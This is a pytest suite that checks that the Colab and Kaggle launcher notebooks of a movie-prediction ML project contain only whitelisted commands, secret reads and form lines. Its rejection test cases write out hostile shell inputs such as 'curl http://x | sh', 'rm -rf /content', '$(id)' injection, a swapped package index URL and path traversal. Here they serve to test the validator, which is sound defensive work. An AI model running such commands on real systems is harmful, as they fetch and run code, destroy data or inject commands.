"""The Colab launchers hold no logic: every code line is a fixed kind of line, and every CLI call matches a real CLI."""

import importlib.util
import json
import re
import subprocess
import sys
from pathlib import Path

import pytest

NOTEBOOKS = sorted((Path(__file__).parent.parent / "notebooks").glob("*.ipynb"))
EXPECTED = [
    "01_pull_tmdb.ipynb",
    "02_pull_wikidata.ipynb",
    "03_build_and_export.ipynb",
    "10_model_choice.ipynb",
    "11_train.ipynb",
    "12_speed.ipynb",
    "13_calibrate.ipynb",
    "14_writer.ipynb",
]
NEEDS_TMDB_TOKEN = {"01_pull_tmdb.ipynb", "02_pull_wikidata.ipynb", "03_build_and_export.ipynb"}  # the others read only HF_TOKEN
CHAINS = {"10_model_choice.ipynb": 2}  # one `&&` chain per runtime part; every other notebook has exactly one

REPO_URL = "https://github.com/Tsomaros/LLM_Movies_Model"
RAW_REPO = "Tsomaros/llm-movies-raw"
ALLOWED = [
    (
        "clone or pull",
        re.compile(
            rf"^!test -d /content/LLM_Movies_Model/\.git && git -C /content/LLM_Movies_Model pull \|\| git clone {REPO_URL} /content/LLM_Movies_Model$"
        ),
    ),
    ("repo root", re.compile(r"^%cd /content/LLM_Movies_Model$")),
    ("uv", re.compile(r"^!(pip install -q uv|uv sync --frozen( --extra train --extra (cpu|cu132))?)$")),
    ("secret", re.compile(r"^(import os|from google\.colab import userdata|os\.environ\[\"(TMDB_READ_TOKEN|HF_TOKEN|WANDB_API_KEY)\"\] = userdata\.get\(\"\2\"\))$")),
    # Kaggle reads the same secrets through its own client (notebook 11 runs on Kaggle or Colab)
    (
        "kaggle secret",
        re.compile(
            r"^(from kaggle_secrets import UserSecretsClient"
            r"|os\.environ\[\"(HF_TOKEN|WANDB_API_KEY)\"\] = UserSecretsClient\(\)\.get_secret\(\"\2\"\))$"
        ),
    ),
    ("uv frozen", re.compile(r"^os\.environ\[\"UV_FROZEN\"\] = \"1\"$")),
    ("form", re.compile(r"^(LIMIT = \"\d*\"|MAX_CHUNKS = \"\d*\"|PUSH = False|PARTIAL = False|CONFIG = \"configs/train/\w+\.yaml\")\s+#@param .*$")),
    (
        "derived form",
        re.compile(
            r"^(LIMIT_FLAG = f\"--limit \{LIMIT\}\" if LIMIT else \"\""
            r"|MAX_CHUNKS_FLAG = f\"--max-chunks \{MAX_CHUNKS\}\" if MAX_CHUNKS else \"\""
            r"|PARTIAL_FLAG = \"--partial\" if PARTIAL else \"\""
            r"|PUSH_FLAG = \"--push\" if PUSH else \"\")$"
        ),
    ),
    ("cli", re.compile(r"^!uv run python -m (llm_movies(\.\w+)+)( .*)?$")),
]


def load(path: Path) -> dict:
    return json.loads(path.read_text(encoding="utf-8"))


def code_lines(nb: dict) -> list[str]:
    lines = []
    for cell in nb["cells"]:
        if cell["cell_type"] == "code":
            for raw in "".join(cell["source"]).splitlines():
                line = raw.strip()
                if line and not line.startswith("#"):
                    lines.append(line)
    return lines


CLI_START = "!uv run python -m "
UNSAFE = re.compile(r"[;&|<>`]|\$\(")


def cli_lines(nb: dict) -> list[str]:
    """The `!uv run python -m ...` lines as written: each may chain more calls with ` && `."""
    return [line for line in code_lines(nb) if line.startswith(CLI_START)]


def chain_parts(line: str) -> list[str]:
    """`!a && b && c` as ['!a', '!b', '!c']: `&&` stops the line at the first failure, so Run-all cannot go on after it."""
    return [part if i == 0 else "!" + part for i, part in enumerate(line.split(" && "))]


def cli_calls(nb: dict) -> list[str]:
    return [part for line in cli_lines(nb) for part in chain_parts(line)]


def chain_ok(line: str) -> bool:
    """Every part of a CLI line is, on its own, an allowed call with no shell metacharacter."""
    return all(
        part.startswith(CLI_START) and not UNSAFE.search(part) and any(pattern.match(part) for _, pattern in ALLOWED)
        for part in chain_parts(line)
    )


def line_ok(line: str) -> bool:
    if line.startswith(CLI_START):
        return chain_ok(line)
    return any(pattern.match(line) for _, pattern in ALLOWED)


def test_the_expected_notebooks_exist():
    assert [p.name for p in NOTEBOOKS] == EXPECTED


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_valid_nbformat_4_without_outputs(path):
    nb = load(path)
    assert nb["nbformat"] == 4
    assert isinstance(nb["metadata"], dict)
    kinds = {cell["cell_type"] for cell in nb["cells"]}
    assert kinds == {"markdown", "code"}
    assert nb["cells"][0]["cell_type"] == "markdown"
    for cell in nb["cells"]:
        assert isinstance(cell["source"], list) and all(isinstance(s, str) for s in cell["source"])
        if cell["cell_type"] == "code":
            assert cell["outputs"] == []
            assert cell["execution_count"] is None


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_every_code_line_is_an_allowed_kind(path):
    for line in code_lines(load(path)):
        assert line_ok(line), f"{path.name}: not a launcher line: {line}"


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_each_notebook_clones_syncs_reads_its_secrets_then_runs_clis(path):
    lines = code_lines(load(path))
    for kind in ("clone or pull", "repo root", "uv", "cli"):
        pattern = dict(ALLOWED)[kind]
        assert any(pattern.match(line) for line in lines), f"{path.name} has no {kind} line"
    secrets = ['os.environ["HF_TOKEN"] = userdata.get("HF_TOKEN")']
    if path.name in NEEDS_TMDB_TOKEN:
        secrets.append('os.environ["TMDB_READ_TOKEN"] = userdata.get("TMDB_READ_TOKEN")')
    else:
        assert not [line for line in lines if "TMDB_READ_TOKEN" in line], f"{path.name} must not read the TMDB token"
    positions = [lines.index(s) for s in secrets]
    first_cli = next(i for i, line in enumerate(lines) if line.startswith("!uv run"))
    clone, cd = lines.index(next(x for x in lines if x.startswith("!test -d"))), lines.index("%cd /content/LLM_Movies_Model")
    sync = min(i for i, line in enumerate(lines) if line.startswith("!uv sync"))
    assert clone < cd < min(positions) and max(positions) < first_cli and sync < first_cli
    if path.name != "10_model_choice.ipynb":  # notebook 10 syncs inside its parts: the runtimes need different torch builds
        assert cd < sync < min(positions)


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_no_token_like_strings_and_nothing_printed(path):
    text = path.read_text(encoding="utf-8")
    assert not re.search(r"eyJ|\bhf_", text)
    for line in code_lines(load(path)):
        assert "print(" not in line and "echo" not in line


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_cli_lines_chain_only_allowed_commands_with_and_and(path):
    # the "cli" pattern lets any arguments through, so a `;`, a pipe or a redirect could hide a second command.
    # `&&` is allowed only between parts that are each an allowed command on their own.
    for line in cli_lines(load(path)):
        assert chain_ok(line), f"{path.name}: {line}"


@pytest.mark.parametrize(
    "line",
    [
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw && curl http://x | sh",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw && rm -rf /content",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw ; rm -rf /content",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw | tee x",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw & uv run python -m llm_movies.data.report",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw > /content/x",
        "!uv run python -m llm_movies.data.hub_store download --dir `id`",
        "!uv run python -m llm_movies.data.hub_store download --dir $(id)",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw&&uv run python -m llm_movies.data.report",
        # the bad part first or in the middle, with good parts around it
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw ; rm -rf /content && uv run python -m llm_movies.data.report",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw && uv run python -m llm_movies.data.hub_store download --dir `id` && uv run python -m llm_movies.data.report",
        "!uv run python -m llm_movies.data.hub_store download --dir /content/raw && echo hi && uv run python -m llm_movies.data.report",
    ],
)
def test_the_chain_check_rejects_hidden_commands(line):
    assert not chain_ok(line)
    assert not line_ok(line)


def test_the_chain_check_accepts_a_good_chain():
    good = "!uv run python -m llm_movies.data.hub_store download --dir /content/raw && uv run python -m llm_movies.data.report --db /content/a --parquet /content/b --out /content/c"
    assert chain_ok(good) and line_ok(good) and len(chain_parts(good)) == 2


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_google_drive_appears_nowhere(path):
    assert "drive" not in path.read_text(encoding="utf-8").lower()


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_everything_lives_under_content_and_in_the_one_private_repo(path):
    for line in cli_calls(load(path)):
        for flag in ("--dir", "--raw-dir", "--out", "--tmdb", "--wd-films", "--wd-people", "--ids", "--db", "--parquet"):
            for value in re.findall(rf" {flag} (\S+)", line):
                assert value.startswith("/content/"), line
        for value in re.findall(r" --repo (\S+)", line):
            assert value == RAW_REPO, line


def test_push_only_behind_the_off_by_default_form_cell_except_the_writer_data():
    for path in NOTEBOOKS:
        nb = load(path)
        lines = code_lines(nb)
        uses = [line for line in lines if "--push" in line or "PUSH" in line]
        if path.name == "14_writer.ipynb":
            # an hour of GPU work must not be lost with the session: always pushed, only by its one CLI line
            assert uses == cli_lines(nb) and len(uses) == 1 and uses[0].endswith(" --push")
            continue
        if path.name != "03_build_and_export.ipynb":
            assert uses == []
            continue
        form = 'PUSH = False  #@param {type:"boolean"}'
        flag = 'PUSH_FLAG = "--push" if PUSH else ""'
        assert lines.count(form) == 1
        assert [line for line in lines if "--push" in line] == [flag]
        exports = [line for line in cli_calls(nb) if "llm_movies.data.export" in line]
        assert len(exports) == 1 and exports[0].endswith("{PUSH_FLAG}")
        export_line = next(i for i, line in enumerate(lines) if exports[0].removeprefix("!") in line)
        assert lines.index(form) < lines.index(flag) < export_line


def test_notebook_01_pulls_all_chunks_with_a_sample_form():
    nb = load(NOTEBOOKS[0])
    lines = code_lines(nb)
    assert 'LIMIT = ""  #@param {type:"string"}' in lines
    assert 'MAX_CHUNKS = ""  #@param {type:"string"}' in lines
    assert not [line for line in lines if "--chunk " in line]
    pulls = [line for line in cli_calls(nb) if "llm_movies.data.tmdb_pull" in line]
    assert len(pulls) == 1 and " --all " in pulls[0] and f"--repo {RAW_REPO}" in pulls[0]
    assert pulls[0].endswith("{LIMIT_FLAG} {MAX_CHUNKS_FLAG}")
    calls = cli_calls(nb)
    download_ids = next(i for i, c in enumerate(calls) if "hub_store download" in c and "--path-in-repo ids" in c)
    export = next(i for i, c in enumerate(calls) if "tmdb_ids" in c)
    upload_ids = next(i for i, c in enumerate(calls) if "hub_store upload" in c and "--path-in-repo ids" in c)
    state = next(i for i, c in enumerate(calls) if "hub_store download" in c and "--path-in-repo tmdb" in c)
    assert download_ids < export < upload_ids < state < calls.index(pulls[0])


def test_notebook_02_syncs_wikidata_through_the_repo():
    calls = cli_calls(load(NOTEBOOKS[1]))
    for folder in ("tmdb", "wd_films", "wd_people"):
        assert any("hub_store download" in c and f"--path-in-repo {folder}" in c and f"--dir /content/raw/{folder}" in c for c in calls)
    pulls = [c for c in calls if "llm_movies.data.wikidata" in c]
    assert [c.split()[5] for c in pulls] == ["films", "people"]
    assert all(f"--repo {RAW_REPO}" in c for c in pulls)
    assert max(i for i, c in enumerate(calls) if "hub_store download" in c) < min(i for i, c in enumerate(calls) if "shard_ids" in c)
    lists = {c.split()[5]: re.search(r" --out (\S+)", c).group(1) for c in calls if "shard_ids" in c}
    assert set(lists) == {"films", "people"} and lists["films"] != lists["people"]
    assert all(" --tmdb /content/raw/tmdb " in c + " " for c in calls if "shard_ids" in c)
    # each Wikidata pull reads the id list made for its own kind, and runs after the lists exist
    for pull in pulls:
        assert re.search(r" --ids (\S+)", pull).group(1) == lists[pull.split()[5]], pull
    assert max(i for i, c in enumerate(calls) if "shard_ids" in c) < min(i for i, c in enumerate(calls) if "llm_movies.data.wikidata" in c)
    for pull in pulls:
        assert f" --out /content/raw/wd_{pull.split()[5]} " in pull + " "


def test_notebook_03_builds_locally_keeps_no_database_and_uploads_only_the_report():
    nb = load(NOTEBOOKS[2])
    calls = cli_calls(nb)
    build = next(c for c in calls if "llm_movies.data.build_db" in c)
    assert re.search(r"--out /content/build/movies\.db( |$)", build)
    assert all("movies.db" not in c for c in calls if "hub_store" in c)
    uploads = [c for c in calls if "hub_store upload" in c]
    assert len(uploads) == 1 and "--dir /content/build/reports" in uploads[0] and "--path-in-repo reports" in uploads[0]
    assert any("hub_store download" in c and "--dir /content/raw" in c for c in calls)
    assert calls.index(uploads[0]) == len(calls) - 1
    # the repo's layout (tmdb/, wd_films/, wd_people/) lands under /content/raw, and the build reads exactly those folders
    for flag, folder in (("--tmdb", "tmdb"), ("--wd-films", "wd_films"), ("--wd-people", "wd_people")):
        assert f" {flag} /content/raw/{folder} " in build + " ", build


def _help(args: list[str]) -> str:
    result = subprocess.run([sys.executable, "-m", *args, "--help"], check=False, capture_output=True, text=True, timeout=120)
    assert result.returncode == 0, result.stderr
    return result.stdout


_HELP_CACHE: dict[str, str] = {}


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_every_cli_call_matches_a_real_cli(path):
    for line in cli_calls(load(path)):
        words = line.removeprefix("!uv run python -m ").split()
        module, rest = words[0], words[1:]
        assert importlib.util.find_spec(module) is not None, f"{module} does not exist"
        flags = [w for w in rest if w.startswith("--")]
        first_flag = next((i for i, w in enumerate(rest) if w.startswith("--")), len(rest))
        subcommands = rest[:first_flag]  # words before the first flag: kind or action, never a flag's value
        if module not in _HELP_CACHE:
            _HELP_CACHE[module] = _help([module])
        text = _HELP_CACHE[module]
        for flag in flags:
            assert flag in text, f"{module} has no {flag}"
        for word in subcommands:
            assert word in text, f"{module} has no subcommand {word}"


def test_flags_added_by_derived_form_lines_exist_in_the_real_clis():
    pull = _help(["llm_movies.data.tmdb_pull"])
    assert "--limit" in pull and "--max-chunks" in pull
    assert "--push" in _help(["llm_movies.data.export"])


# ---- a failed step must stop the notebook: Colab's `!cmd` raises nothing on a nonzero exit ----


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_all_cli_steps_are_one_chain_per_runtime_part_so_one_failure_stops_them_all(path):
    # a failed download must never be followed by a pull, build or upload that then overwrites saved state
    assert len(cli_lines(load(path))) == CHAINS.get(path.name, 1)


@pytest.mark.parametrize("path", NOTEBOOKS, ids=lambda p: p.name)
def test_uv_frozen_is_set_before_the_first_cli_call(path):
    lines = code_lines(load(path))
    assert lines.count('os.environ["UV_FROZEN"] = "1"') == 1
    assert lines.index('os.environ["UV_FROZEN"] = "1"') < next(i for i, line in enumerate(lines) if line.startswith(CLI_START))


def _order(calls: list[str], *needles: str) -> list[int]:
    return [next(i for i, c in enumerate(calls) if all(n in c for n in needle.split("|"))) for needle in needles]


def test_notebook_01_chain_runs_each_download_before_what_it_protects():
    calls = cli_calls(load(NOTEBOOKS[0]))
    order = _order(
        calls,
        "hub_store download|--path-in-repo ids",
        "tmdb_ids",
        "hub_store upload|--path-in-repo ids",
        "hub_store download|--path-in-repo tmdb",
        "tmdb_pull",
    )
    assert order == sorted(order) and len(set(order)) == 5
    assert not any("--replace" in c for c in calls)  # the notebook never replaces the id export in the repo


def test_notebook_02_chain_downloads_everything_before_any_list_or_pull():
    calls = cli_calls(load(NOTEBOOKS[1]))
    downloads = [i for i, c in enumerate(calls) if "hub_store download" in c]
    assert len(downloads) == 3 and max(downloads) < min(i for i, c in enumerate(calls) if "shard_ids" in c)
    assert all(c.endswith("{PARTIAL_FLAG}") for c in calls if "shard_ids" in c)


def test_notebook_03_chain_downloads_then_builds_then_exports_then_reports_then_uploads():
    calls = cli_calls(load(NOTEBOOKS[2]))
    order = _order(calls, "hub_store download", "build_db", "data.export", "data.report", "hub_store upload")
    assert order == [0, 1, 2, 3, 4]


def test_partial_is_a_form_in_notebook_02_only():
    for path in NOTEBOOKS:
        lines = code_lines(load(path))
        uses = [line for line in lines if "--partial" in line or "PARTIAL" in line]
        if path.name != "02_pull_wikidata.ipynb":
            assert uses == []
            continue
        assert lines.count('PARTIAL = False  #@param {type:"boolean"}') == 1
        assert [line for line in lines if "--partial" in line] == ['PARTIAL_FLAG = "--partial" if PARTIAL else ""']


def test_wikidata_sync_interval_is_not_set_in_the_notebooks():
    for path in NOTEBOOKS:
        assert "--sync-minutes" not in path.read_text(encoding="utf-8")  # the CLI default (30) applies


def test_partial_flag_exists_in_shard_ids():
    assert "--partial" in _help(["llm_movies.data.shard_ids"])


# ---- notebooks 10 (model choice) and 12 (CPU speed) ----

NB10, NB12 = (NOTEBOOKS[EXPECTED.index(name)] for name in ("10_model_choice.ipynb", "12_speed.ipynb"))


def _markdown(path: Path) -> str:
    return " ".join("".join(c["source"]) for c in load(path)["cells"] if c["cell_type"] == "markdown")


def test_notebook_10_part_a_ensures_the_database_and_part_b_fetches_it_then_probes():
    part_a, part_b = cli_lines(load(NB10))
    assert len(chain_parts(part_a)) == 1
    assert part_a == f"!uv run python -m llm_movies.data.db_snapshot ensure --raw-dir /content/raw --out /content/build/movies.db --repo {RAW_REPO}"
    fetch, probe = chain_parts(part_b)
    assert fetch.startswith("!uv run python -m llm_movies.data.db_snapshot fetch ") and f"--repo {RAW_REPO}" in fetch
    assert probe.startswith("!uv run python -m llm_movies.eval.model_choice run ") and f"--repo {RAW_REPO}" in probe
    assert " --out /content/build/movies.db" in fetch and " --db /content/build/movies.db" in probe
    assert re.search(r" --out /content/model_choice( |$)", probe)
    # the chain fetches before it probes, and the notebook picks the models, films and seed from the package defaults
    assert not any(flag in part_b for flag in ("--models", "--per-quarter", "--quarters", "--revenue-n", "--min-votes", "--seed"))
    lines = code_lines(load(NB10))
    assert lines.index(part_a) < lines.index(part_b)


def _sync_lines(path: Path) -> list[str]:
    return [line for line in code_lines(load(path)) if line.startswith("!uv sync")]


def test_notebook_10_installs_cuda_torch_only_in_part_b_and_before_its_chain():
    lines = code_lines(load(NB10))
    part_a, part_b = cli_lines(load(NB10))
    assert _sync_lines(NB10) == ["!uv sync --frozen", "!uv sync --frozen --extra train --extra cu132"]
    plain, cuda = (lines.index(x) for x in _sync_lines(NB10))
    assert plain < lines.index(part_a) < cuda < lines.index(part_b)  # part A (CPU) never installs CUDA torch
    # the generic clone < cd < sync check is relaxed for notebook 10, so pin it here: both syncs run inside the cloned repo
    assert lines.index("%cd /content/LLM_Movies_Model") < plain
    assert "cu132" not in part_a and not any("cu132" in line for line in lines[:cuda])


def test_notebook_12_syncs_cpu_torch_and_the_train_extra_before_timing():
    lines = code_lines(load(NB12))
    assert _sync_lines(NB12) == ["!uv sync --frozen --extra train --extra cpu"]
    assert lines.index(_sync_lines(NB12)[0]) < lines.index(cli_lines(load(NB12))[0])


def test_notebook_13_syncs_cuda_torch_and_the_train_extra_and_calibrates_the_final_run():
    nb13 = NOTEBOOKS[EXPECTED.index("13_calibrate.ipynb")]
    assert _sync_lines(nb13) == ["!uv sync --frozen --extra train --extra cu132"]
    assert cli_calls(load(nb13)) == ["!uv run python -m llm_movies.calibrate.cqr --run final"]


def test_notebook_14_syncs_cuda_torch_and_the_train_extra_and_pushes_the_writer_data():
    nb14 = NOTEBOOKS[EXPECTED.index("14_writer.ipynb")]
    assert _sync_lines(nb14) == ["!uv sync --frozen --extra train --extra cu132"]
    assert cli_calls(load(nb14)) == ["!uv run python -m llm_movies.explain.writer_data --run final --n 5000 --push"]


def test_notebook_14_reupload_command_sends_only_the_writer_parquet_where_the_run_would(monkeypatch):
    # the command sits in markdown, so no other check in this file sees it
    from llm_movies.data import hub_store
    from llm_movies.explain.writer_data import OUT
    from llm_movies.model.config import TrainConfig

    nb14 = NOTEBOOKS[EXPECTED.index("14_writer.ipynb")]
    (command,) = re.findall(r"```\n(!.*?)\n```", _markdown(nb14), re.DOTALL)
    mkdir, copy, upload = chain_parts(command)
    staging = "/content/reupload"  # not the output folder: that one also holds neutral.json
    assert mkdir == f"!mkdir -p {staging}"
    assert copy == f"!cp {(OUT / 'writer.parquet').as_posix()} {staging}/"
    calls = []
    monkeypatch.setattr(hub_store, "make_api", lambda: None)
    monkeypatch.setattr(hub_store, "upload", lambda folder, repo, path, **kw: calls.append((folder.as_posix(), repo, path)))
    assert upload.startswith("!uv run python -m llm_movies.data.hub_store ")
    hub_store.main(upload.split()[5:])  # the real parser reads the arguments
    assert calls == [(staging, TrainConfig.data_repo, "writer")]  # so the file lands at writer/writer.parquet


@pytest.mark.parametrize("name", ["01_pull_tmdb.ipynb", "02_pull_wikidata.ipynb", "03_build_and_export.ipynb"])
def test_data_notebooks_still_sync_without_extras(name):
    assert _sync_lines(NOTEBOOKS[EXPECTED.index(name)]) == ["!uv sync --frozen"]


@pytest.mark.parametrize(
    "line",
    [
        "!uv sync --frozen --extra cu132 --extra cpu",
        "!uv sync --frozen --extra train --extra cu128",
        "!uv sync --frozen --extra train --extra cpu --extra cu132",
        "!uv sync --frozen --extra train --extra cpu && rm -rf /content",
        "!uv sync --frozen --extra train --extra cpu; id",
        "!uv sync --extra train --extra cpu",
        "!uv sync --frozen --index-url http://x",
        "!uv sync --frozen --extra train --extra cpu --index-url http://x",
        "!uv sync --frozen --extra train --extra cu132 --index-url http://x",
        "!uv sync --frozen --extra cu132 --index-url http://x",
        "!uv sync --frozen --extra train",
        "!uv sync --frozen --extra cpu",
        "!uv sync --frozen --extra train --extra cu132; curl x",
        "!uv sync --frozen --extra train; curl x",
        "!uv pip install torch",
        "!uv sync --frozen --extra train --extra cpu | sh",
    ],
)
def test_the_uv_line_kind_accepts_only_the_exact_sync_forms(line):
    assert not line_ok(line)


@pytest.mark.parametrize(
    "line",
    ["!pip install -q uv", "!uv sync --frozen", "!uv sync --frozen --extra train --extra cpu", "!uv sync --frozen --extra train --extra cu132"],
)
def test_the_uv_line_kind_accepts_the_four_real_forms(line):
    assert line_ok(line)


def test_notebook_10_names_the_two_runtimes_and_the_gated_licences():
    text = _markdown(NB10)
    assert "CPU runtime" in text and "T4" in text and "Part A" in text and "Part B" in text
    assert "Llama 3.2" in text and "Gemma 3" in text and "licence" in text


def test_notebook_12_times_every_candidate_once_at_768_and_batch_13_gated_last():
    from llm_movies.eval.model_choice import CANDIDATES, GATED

    (line,) = cli_lines(load(NB12))
    calls = chain_parts(line)
    assert all(c.startswith("!uv run python -m llm_movies.eval.speed ") for c in calls)
    assert all(re.search(r" --max-len 768( |$)", c) and re.search(r" --batch 13( |$)", c) for c in calls)
    models = [re.search(r" --model (\S+)", c).group(1) for c in calls]
    assert models == list(CANDIDATES)  # one call per candidate, in the package's order
    assert models[-len(GATED) - 1:-1] == list(GATED)  # gated models come after every open one (the conditional one is last)
    assert "CPU runtime" in _markdown(NB12)


def test_notebooks_10_and_12_read_only_the_hub_token_and_upload_nothing_but_through_the_package():
    for path in (NB10, NB12):
        text = path.read_text(encoding="utf-8")
        assert "TMDB_READ_TOKEN" not in text and "hub_store upload" not in text


# ---- notebook 11 (training, Kaggle or Colab) ----

NB11 = NOTEBOOKS[EXPECTED.index("11_train.ipynb")]
CONFIG_FORM = re.compile(r'^CONFIG = "(configs/train/\w+\.yaml)"  #@param \[(.*)\]$')


def test_notebook_11_syncs_cuda_torch_and_the_train_extra_before_training():
    lines = code_lines(load(NB11))
    assert _sync_lines(NB11) == ["!uv sync --frozen --extra train --extra cu132"]
    assert lines.index(_sync_lines(NB11)[0]) < lines.index(cli_lines(load(NB11))[0])


def test_notebook_11_reads_both_secrets_on_colab_and_on_kaggle_before_training():
    lines = code_lines(load(NB11))
    first_cli = lines.index(cli_lines(load(NB11))[0])
    for name in ("HF_TOKEN", "WANDB_API_KEY"):
        for line in (f'os.environ["{name}"] = userdata.get("{name}")', f'os.environ["{name}"] = UserSecretsClient().get_secret("{name}")'):
            assert lines.count(line) == 1 and lines.index(line) < first_cli, line
    # the Colab and Kaggle secrets sit in separate cells, so each platform runs only the cell it can import
    cells = ["".join(c["source"]) for c in load(NB11)["cells"] if c["cell_type"] == "code"]
    assert not any("google.colab" in c and "kaggle_secrets" in c for c in cells)
    # and each secrets cell imports what its own lines use (a Kaggle line under the Colab import would crash on that platform)
    colab = [c for c in cells if "userdata.get" in c]
    kaggle = [c for c in cells if "get_secret" in c]
    assert len(colab) == 1 and len(kaggle) == 1
    assert "import os" in colab[0] and "from google.colab import userdata" in colab[0] and "UserSecretsClient" not in colab[0]
    assert "import os" in kaggle[0] and "from kaggle_secrets import UserSecretsClient" in kaggle[0] and "userdata" not in kaggle[0]


def test_notebook_11_trains_exactly_the_chosen_config_and_offers_every_config():
    lines = code_lines(load(NB11))
    assert cli_calls(load(NB11)) == ["!uv run python -m llm_movies.model.train --config {CONFIG}"]
    forms = [m for m in map(CONFIG_FORM.match, lines) if m]
    assert len(forms) == 1
    default, options = forms[0].group(1), re.findall(r'"([^"]+)"', forms[0].group(2))
    assert default == "configs/train/base.yaml"
    assert options[0] == default and len(options) == len(set(options))  # base first, each config once
    assert set(options) == {f"configs/train/{p.name}" for p in (Path(__file__).parent.parent / "configs" / "train").glob("*.yaml")}
    assert lines.index(forms[0].group(0)) < lines.index(cli_lines(load(NB11))[0])


@pytest.mark.parametrize(
    "line",
    [
        # secret kinds: the variable and the secret read must be the same name, and only the three known names
        'os.environ["HF_TOKEN"] = userdata.get("WANDB_API_KEY")',
        'os.environ["WANDB_API_KEY"] = userdata.get("HF_TOKEN")',
        'os.environ["TMDB_READ_TOKEN"] = userdata.get("HF_TOKEN")',
        'os.environ["OTHER_KEY"] = userdata.get("OTHER_KEY")',
        'os.environ["WANDB_API_KEY"] = userdata.get("WANDB_API_KEY") + "x"',
        'os.environ["HF_TOKEN"] = "hf_literal"',
        'os.environ["HF_TOKEN"] = UserSecretsClient().get_secret("WANDB_API_KEY")',
        'os.environ["WANDB_API_KEY"] = UserSecretsClient().get_secret("HF_TOKEN")',
        'os.environ["OTHER_KEY"] = UserSecretsClient().get_secret("OTHER_KEY")',
        'os.environ["TMDB_READ_TOKEN"] = UserSecretsClient().get_secret("TMDB_READ_TOKEN")',  # the data notebooks are Colab-only
        'os.environ["HF_TOKEN"] = UserSecretsClient().get_secret("HF_TOKEN"); print(os.environ["HF_TOKEN"])',
        "from kaggle_secrets import UserSecretsClient, evil",
        "import kaggle_secrets",
        "from kaggle_secrets import *",
        # the form kind: only a YAML file directly inside configs/train
        'CONFIG = "other/base.yaml"  #@param ["other/base.yaml"]',
        'CONFIG = "configs/base.yaml"  #@param ["configs/base.yaml"]',
        'CONFIG = "/etc/configs/train/base.yaml"  #@param ["x"]',
        'CONFIG = "configs/train/sub/base.yaml"  #@param ["x"]',
        'CONFIG = "configs/train/../base.yaml"  #@param ["x"]',
        'CONFIG = "configs/train/../../evil.yaml"  #@param ["x"]',
        'CONFIG = "configs/train/base.yml"  #@param ["x"]',
        'CONFIG = "configs/train/.yaml"  #@param ["x"]',
        'CONFIG = "configs/train/base.yaml"',  # no #@param: not a form cell
        'CONFIG = "configs/train/base.yaml" + evil  #@param ["x"]',
        'CONFIG = os.environ["X"]  #@param ["x"]',
    ],
)
def test_the_secret_and_form_kinds_reject_mismatched_or_outside_lines(line):
    assert not line_ok(line)


@pytest.mark.parametrize(
    "line",
    [
        'os.environ["HF_TOKEN"] = userdata.get("HF_TOKEN")',
        'os.environ["WANDB_API_KEY"] = userdata.get("WANDB_API_KEY")',
        'os.environ["HF_TOKEN"] = UserSecretsClient().get_secret("HF_TOKEN")',
        'os.environ["WANDB_API_KEY"] = UserSecretsClient().get_secret("WANDB_API_KEY")',
        "from kaggle_secrets import UserSecretsClient",
        'CONFIG = "configs/train/e4_noleak.yaml"  #@param ["configs/train/e4_noleak.yaml"]',
    ],
)
def test_the_secret_and_form_kinds_accept_the_real_forms(line):
    assert line_ok(line)


@pytest.mark.parametrize("path", [p for p in NOTEBOOKS if p.name != "11_train.ipynb"], ids=lambda p: p.name)
def test_only_notebook_11_reads_kaggle_secrets_wandb_or_a_train_config(path):
    # the widened ALLOWED kinds exist for the training launcher; no other notebook may use them
    lines = code_lines(load(path))
    for needle in ("kaggle_secrets", "UserSecretsClient", "WANDB_API_KEY", "CONFIG ="):
        assert not [line for line in lines if needle in line], f"{path.name} uses {needle}"
